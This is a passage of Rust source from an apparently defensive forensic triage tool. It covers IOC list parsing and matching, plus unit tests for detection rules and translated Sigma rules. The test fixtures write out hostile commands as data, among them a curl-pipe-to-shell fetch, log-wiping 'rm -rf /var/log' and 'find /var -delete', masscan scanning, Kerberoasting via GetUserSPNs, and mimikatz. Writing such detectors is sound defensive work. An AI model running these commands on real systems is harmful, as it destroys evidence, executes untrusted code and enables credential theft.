    }
}

fn collect_yaml(path: &Path, out: &mut Vec<PathBuf>, depth: usize) -> Result<(), String> {
    let meta = fs::symlink_metadata(path).map_err(|e| format!("{}: {e}", path.display()))?;
    if meta.is_file() {
        out.push(path.to_path_buf());
    } else if meta.is_dir() && depth < 8 {
        for item in fs::read_dir(path).map_err(|e| format!("{}: {e}", path.display()))?.flatten() {
            let child = item.path();
            let yaml = child.extension().is_some_and(|ext| ext == "yml" || ext == "yaml");
            let Ok(kind) = item.file_type() else { continue };
            if kind.is_dir() || kind.is_file() && yaml {
                collect_yaml(&child, out, depth + 1)?;
            }
        }
    }
    Ok(())
}

/// The rules nixcavate ships: findings that need no code, on records and on triaged files.
pub const BUILTIN_RULES: &str = include_str!("../rules/builtin.yml");

/// What kind of indicator a value is.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum IocKind {
    Ip,
    Domain,
    Hash,
    Path,
    Text,
}

#[derive(Clone, Debug)]
pub struct Ioc {
    pub kind: IocKind,
    pub value: String,
    pub note: String,
}

/// Indicators to look for in every record and in the text of triaged files.
pub struct Iocs {
    pub items: Vec<Ioc>,
    matcher: Option<AhoCorasick>,
}

fn ioc_kind(value: &str) -> IocKind {
    let hex =
        value.len() >= 32 && [32, 40, 64, 128].contains(&value.len()) && value.chars().all(|c| c.is_ascii_hexdigit());
    let v4 = value.split('.').count() == 4 && value.split('.').all(|part| part.parse::<u8>().is_ok());
    let v6 = value.contains(':') && value.chars().all(|c| c.is_ascii_hexdigit() || c == ':' || c == '.');
    if hex {
        IocKind::Hash
    } else if v4 || v6 {
        IocKind::Ip
    } else if value.contains('/') || value.contains('\\') {
        IocKind::Path
    } else if value.contains('.') && !value.contains(' ') && value.split('.').all(|p| !p.is_empty()) {
        IocKind::Domain
    } else {
        IocKind::Text
    }
}

impl Iocs {
    pub fn empty() -> Iocs {
        Iocs { items: Vec::new(), matcher: None }
    }

    /// Reads an IOC file: YAML (`iocs:` with `ips`, `domains`, `hashes`, `paths`, `strings`;
    /// each a list of values or of `{value, note}`), or plain text with one value per line
    /// (`#` starts a comment). Values shorter than four characters are refused: they would
    /// match everywhere.
    pub fn from_text(text: &str) -> Result<Iocs, String> {
        let mut items = Vec::new();
        let mut push = |kind: Option<IocKind>, value: &str, note: &str| -> Result<(), String> {
            let value = value.trim();
            if value.is_empty() {
                return Ok(());
            }
            if value.chars().count() < 4 {
                return Err(format!("IOC `{value}` is shorter than four characters and would match everywhere"));
            }
            items.push(Ioc {
                kind: kind.unwrap_or_else(|| ioc_kind(value)),
                value: value.to_string(),
                note: note.to_string(),
            });
            Ok(())
        };
        let yaml: Option<Value> = serde_saphyr::from_str::<Value>(text).ok().filter(Value::is_object);
        if let Some(Value::Object(top)) = yaml {
            let body = top.get("iocs").and_then(Value::as_object).unwrap_or(&top);
            for (key, values) in body {
                let kind = match key.to_ascii_lowercase().as_str() {
                    "ips" | "ip" | "addresses" => Some(IocKind::Ip),
                    "domains" | "domain" | "hosts" | "hostnames" => Some(IocKind::Domain),
                    "hashes" | "hash" | "sha256" | "sha1" | "md5" => Some(IocKind::Hash),
                    "paths" | "path" | "files" | "filenames" => Some(IocKind::Path),
                    "strings" | "string" | "text" | "keywords" | "users" | "urls" => Some(IocKind::Text),
                    other => {
                        return Err(format!("unknown IOC list `{other}` (use ips, domains, hashes, paths or strings)"))
                    }
                };
                let list = values.as_array().ok_or_else(|| format!("IOC list `{key}` must be a list"))?;
                for item in list {
                    match item {
                        Value::String(value) => push(kind, value, "")?,
                        Value::Number(value) => push(kind, &value.to_string(), "")?,
                        Value::Object(entry) => push(kind, text_field(entry, "value"), text_field(entry, "note"))?,
                        _ => return Err(format!("an entry of IOC list `{key}` must be a value or {{value, note}}")),
                    }
                }
            }
        } else {
            for line in text.lines() {
                let line = line.split('#').next().unwrap_or("");
                push(None, line, "")?;
            }
        }
        let patterns: Vec<String> = items.iter().map(|ioc| ioc.value.to_lowercase()).collect();
        let matcher = if patterns.is_empty() {
            None
        } else {
            Some(
                AhoCorasickBuilder::new()
                    .ascii_case_insensitive(true)
                    .build(&patterns)
                    .map_err(|e| format!("the IOC list cannot be compiled: {e}"))?,
            )
        };
        Ok(Iocs { items, matcher })
    }

    pub fn from_file(path: &Path) -> Result<Iocs, String> {
        let text = fs::read_to_string(path).map_err(|e| format!("{}: {e}", path.display()))?;
        Iocs::from_text(&text).map_err(|e| format!("{}: {e}", path.display()))
    }

    pub fn is_empty(&self) -> bool {
        self.items.is_empty()
    }

    /// The indicators found in `haystack`, each once. An address or a hash must stand alone:
    /// `10.0.0.1` does not match in `110.0.0.12`.
    pub fn find(&self, haystack: &[u8]) -> Vec<&Ioc> {
        let Some(matcher) = &self.matcher else { return Vec::new() };
        let mut found: Vec<usize> = Vec::new();
        for hit in matcher.find_overlapping_iter(haystack) {
            let ioc = &self.items[hit.pattern().as_usize()];
            let boundary = |byte: Option<&u8>| match ioc.kind {
                IocKind::Ip => !byte.is_some_and(|b| b.is_ascii_digit() || *b == b'.' && false),
                IocKind::Hash => !byte.is_some_and(u8::is_ascii_hexdigit),
                IocKind::Domain => !byte.is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'-'),
                IocKind::Path | IocKind::Text => true,
            };
            let before = hit.start().checked_sub(1).and_then(|i| haystack.get(i));
            if boundary(before) && boundary(haystack.get(hit.end())) && !found.contains(&hit.pattern().as_usize()) {
                found.push(hit.pattern().as_usize());
            }
        }
        found.into_iter().map(|index| &self.items[index]).collect()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn load(text: &str) -> RuleSet {
        let mut set = RuleSet::default();
        set.add_text(text, "test.yml", Origin::Native);
        set
    }

    fn history(command: &str) -> Value {
        json!({"host":"web01","artifact":"bash-history","source_path":"root/.bash_history","source_line":3,
               "user":"root","time":null,"command":command})
    }

    #[test]
    fn the_native_format_from_the_documentation() {
        let set = load(
            r"
id: linux-log-destruction
artifact: bash-history
severity: critical
match:
  command_regex: '\bfind\s+/var\b.*-delete|rm\s+-rf\s+/var/log'
attack: T1070.002
",
        );
        assert!(set.rejected.is_empty(), "{:?}", set.rejected);
        let rule = &set.rules[0];
        assert_eq!((rule.level, rule.technique.as_str()), (Level::Critical, "T1070.002"));
        assert!(rule.applies_to("bash-history") && !rule.applies_to("syslog"));
        assert!(rule.matches(&history("sudo find /var -type f -delete")));
        assert!(rule.matches(&history("RM -RF /var/log")), "matching ignores case");
        assert!(!rule.matches(&history("find /tmp -delete")));
        let finding = rule.finding(&history("sudo find /var -type f -delete"));
        assert_eq!(
            (finding.id.as_str(), finding.detector, finding.source_line),
            ("linux-log-destruction", "rule", Some(3))
        );
    }

    #[test]
    fn every_operator() {
        let set = load(
            r"
rules:
  - id: equals-list
    match: {user: [root, admin]}
  - id: contains-all
    match: {command|contains|all: [curl, '| sh']}
  - id: starts-ends
    match: {command_startswith: sudo, command_endswith: -delete}
  - id: numbers
    artifact: haproxy-log
    match: {status_gte: 500, status_lt: 600, termination_state: 'SC--'}
  - id: negated
    match: {command_contains: chmod}
    not: {command_contains: '+x'}
  - id: any-of
    any:
      - {command_contains: nmap}
      - {command_contains: masscan}
  - id: exists
    match: {time|exists: false, command|exists: true}
  - id: wildcard
    match: {source_path: 'home/*/.bash_history'}
  - id: keyword
    match: {any_contains: kerberoast}
  - id: cased
    match: {command|contains|cased: GetUserSPNs}
",
        );
        assert!(set.rejected.is_empty(), "{:?}", set.rejected);
        let matched = |record: &Value| -> Vec<&str> {
            set.rules.iter().filter(|r| r.matches(record)).map(|r| r.id.as_str()).collect()
        };
        assert_eq!(matched(&history("curl http://x/a | sh")), ["equals-list", "contains-all", "exists"]);
        assert_eq!(matched(&history("sudo find /var -delete")), ["equals-list", "starts-ends", "exists"]);
        assert_eq!(matched(&history("chmod u+s /tmp/x")), ["equals-list", "negated", "exists"]);
        assert_eq!(matched(&history("chmod +x a")), ["equals-list", "exists"]);
        assert_eq!(matched(&history("masscan 10.0.0.0/8")), ["equals-list", "any-of", "exists"]);
        assert_eq!(
            matched(&history("python GetUserSPNs.py; echo Kerberoast")),
            ["equals-list", "exists", "keyword", "cased"]
        );
        assert_eq!(matched(&history("python getuserspns.py")), ["equals-list", "exists"]);
        let proxy =
            json!({"artifact":"haproxy-log","status":503,"termination_state":"SC--","time":"2026-12-04T20:00:00Z"});
        assert_eq!(matched(&proxy), ["numbers"]);
        let ok = json!({"artifact":"haproxy-log","status":200,"termination_state":"SC--"});
        assert_eq!(matched(&ok), Vec::<&str>::new());
        let other = json!({"artifact":"bash-history","source_path":"home/alice/.bash_history","user":"alice","command":"ls","time":"2026-01-01T00:00:00Z"});
        assert_eq!(matched(&other), ["wildcard"]);
    }

    #[test]
    fn what_is_not_supported_is_rejected_and_says_why() {
        let set = load(
            r"
rules:
  - id: bad-modifier
    match: {command|base64offset|contains: x}
  - id: bad-regex
    match: {command_regex: '('}
  - id: no-match
    severity: high
  - id: bad-severity
    severity: urgent
    match: {command: x}
  - id: bad-artifact
    artifact: no-such-artifact
    match: {command: x}
  - id: typo
    mtach: {command: x}
  - id: wildcard-in-contains
    match: {command_contains: 'a*b'}
  - id: fine
    match: {command: x}
  - id: fine
    match: {command: y}
",
        );
        let rejected: Vec<(&str, &str)> = set.rejected.iter().map(|r| (r.rule.as_str(), r.reason.as_str())).collect();
        assert_eq!(set.rules.len(), 1, "{rejected:?}");
        let reason = |id: &str| rejected.iter().find(|(rule, _)| *rule == id).map(|(_, reason)| *reason).unwrap_or("");
        assert!(reason("bad-modifier").contains("base64offset"));
        assert!(reason("bad-regex").contains("regular expression"));
        assert!(reason("no-match").contains("`match` or `any`"));
        assert!(reason("bad-severity").contains("urgent"));
        assert!(reason("bad-artifact").contains("no-such-artifact"));
        assert!(reason("typo").contains("mtach"));
        assert!(reason("wildcard-in-contains").contains("wildcard"));
        assert!(reason("fine").contains("already loaded"));
    }

    const SIGMA: &str = r"
title: Destructive Deletion Under A Log Directory
id: 0a7a0c3f-1c5e-4b7b-9a53-6f0c6f8b2a11
status: stable
level: critical
tags:
  - attack.defense_evasion
  - attack.t1070.002
logsource:
  product: linux
  category: process_creation
detection:
  selection_find:
    Image|endswith: '/find'
    CommandLine|contains|all:
      - '/var'
      - '-delete'
  selection_rm:
    CommandLine|contains: 'rm -rf /var/log'
  filter:
    CommandLine|contains: '/var/tmp'
  condition: 1 of selection_* and not filter
falsepositives:
  - Log rotation scripts
---
title: Windows Only
logsource: {product: windows, category: process_creation}
detection:
  sel: {CommandLine|contains: mimikatz}
  condition: sel
---
title: Count Rule
logsource: {product: linux, service: auditd}
detection:
  sel: {type: EXECVE}
  condition: sel | count() > 10
---
title: Audit Argument
logsource: {product: linux, service: auditd}
detection:
  sel: {a0: chmod, a1|contains: '777'}
  condition: sel
---
title: Web Scanner
logsource: {category: webserver}
detection:
  sel:
    sc-status: 503
    cs-uri-stem|startswith: '/app/'
  condition: sel
";

    #[test]
    fn sigma_rules_are_translated_or_refused() {
        let set = load(SIGMA);
        let ids: Vec<&str> = set.rules.iter().map(|r| r.title.as_str()).collect();
        assert_eq!(ids, ["Destructive Deletion Under A Log Directory", "Windows Only", "Web Scanner"]);
        let rejected: Vec<(&str, &str)> = set.rejected.iter().map(|r| (r.rule.as_str(), r.reason.as_str())).collect();
        assert_eq!(rejected.len(), 2, "{rejected:?}");
        assert!(rejected[0].1.contains("aggregates"), "{rejected:?}");
        assert!(rejected[1].1.contains("EXECVE argument"), "{rejected:?}");

        let rule = &set.rules[0];
        assert_eq!((rule.origin, rule.level, rule.confidence), (Origin::Sigma, Level::Critical, Confidence::High));
        assert_eq!((rule.technique.as_str(), rule.tactic.as_str()), ("T1070.002", "defense evasion"));
        assert!(rule.validation.contains("Log rotation"));
        // A history line has no image path: the command word stands in for it.
        assert!(rule.matches(&history("find /var -type f -delete")));
        assert!(rule.matches(&history("rm -rf /var/log/")));
        assert!(!rule.matches(&history("find /var/tmp -delete")), "the filter excludes it");
        assert!(!rule.matches(&history("grep find /var -delete")));
        let audit =
            json!({"artifact":"audit-log","record_type":"SYSCALL","exe":"/usr/bin/find","command":"find /var -delete"});
        assert!(rule.matches(&audit));

        let windows = &set.rules[1];
        assert!(windows.unavailable.as_deref().is_some_and(|r| r.contains("windows")));
        assert!(!windows.applies_to("bash-history"));

        let web = &set.rules[2];
        assert!(web.matches(&json!({"artifact":"haproxy-log","status":503,"request":"GET /app/x?y HTTP/1.1"})));
        assert!(!web.matches(&json!({"artifact":"haproxy-log","status":200,"request":"GET /app/x HTTP/1.1"})));
    }

    #[test]
    fn eligibility_says_what_the_evidence_lacks() {
        let set = load(SIGMA);
        let parsed = ["bash-history", "syslog"];
        let mut matches = BTreeMap::new();
        matches.insert(set.rules[0].id.clone(), 2u64);
        let statuses = set.statuses(&parsed, &matches);
        assert_eq!(statuses[0].status, "matched");
        assert_eq!(statuses[1].status, "ineligible");
        assert!(statuses[1].reason.contains("not a Unix system"));
        assert_eq!(statuses[2].status, "ineligible");
        assert!(statuses[2].reason.contains("web-access-log"), "{}", statuses[2].reason);
        // With a web log parsed the web rule is eligible and simply did not match.
        let statuses = set.statuses(&["haproxy-log"], &BTreeMap::new());
        assert_eq!(statuses[2].status, "no_match");
        assert_eq!(statuses[0].status, "ineligible", "no command source was parsed");
    }

    #[test]
    fn the_builtin_rules_load() {
        let mut set = RuleSet::default();
        set.add_text(BUILTIN_RULES, "builtin", Origin::Builtin);
        assert!(set.rejected.is_empty(), "{:?}", set.rejected);
        assert!(set.rules.len() >= 8);
        assert!(set.rules.iter().all(|r| !r.title.is_empty() && !r.technique.is_empty()));
    }

    #[test]
    fn iocs_are_typed_and_matched_on_boundaries() {
        let iocs = Iocs::from_text(
            "iocs:\n  ips: [203.0.113.9]\n  domains: [{value: evil.example, note: c2}]\n  hashes:\n    - 9F86D081884C7D659A2FEAA0C55AD015A3BF4F1B2B0B822CD15D6C15B0F00A08\n  paths: [/tmp/ReadStore.class]\n  strings: [zq7probe]\n",
        )
        .unwrap();
        assert_eq!(iocs.items.len(), 5);
        let found = |text: &str| iocs.find(text.as_bytes()).iter().map(|i| i.value.clone()).collect::<Vec<_>>();
        assert_eq!(found("GET / from 203.0.113.9:443"), ["203.0.113.9"]);
        assert_eq!(found("from 203.0.113.99 and 1203.0.113.9"), Vec::<String>::new());
        assert_eq!(found("dns www.EVIL.example."), ["evil.example"]);
        assert_eq!(found("notevil.example"), Vec::<String>::new());
        assert_eq!(found("sha256=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08 ok").len(), 1);
        assert_eq!(
            found("java -cp /tmp ReadStore; ls /tmp/ReadStore.class; GET /zq7probe/x"),
            ["/tmp/ReadStore.class", "zq7probe"]
        );

        let plain = Iocs::from_text("# case indicators\n198.51.100.7\nbad.example  # c2\n\n").unwrap();
        assert_eq!(plain.items.iter().map(|i| i.kind).collect::<Vec<_>>(), [IocKind::Ip, IocKind::Domain]);
        assert!(Iocs::from_text("ab\n").is_err(), "too short to be an indicator");
        assert!(Iocs::from_text("iocs:\n  colours: [red]\n").is_err());
        assert!(Iocs::empty().find(b"anything").is_empty());
    }
}
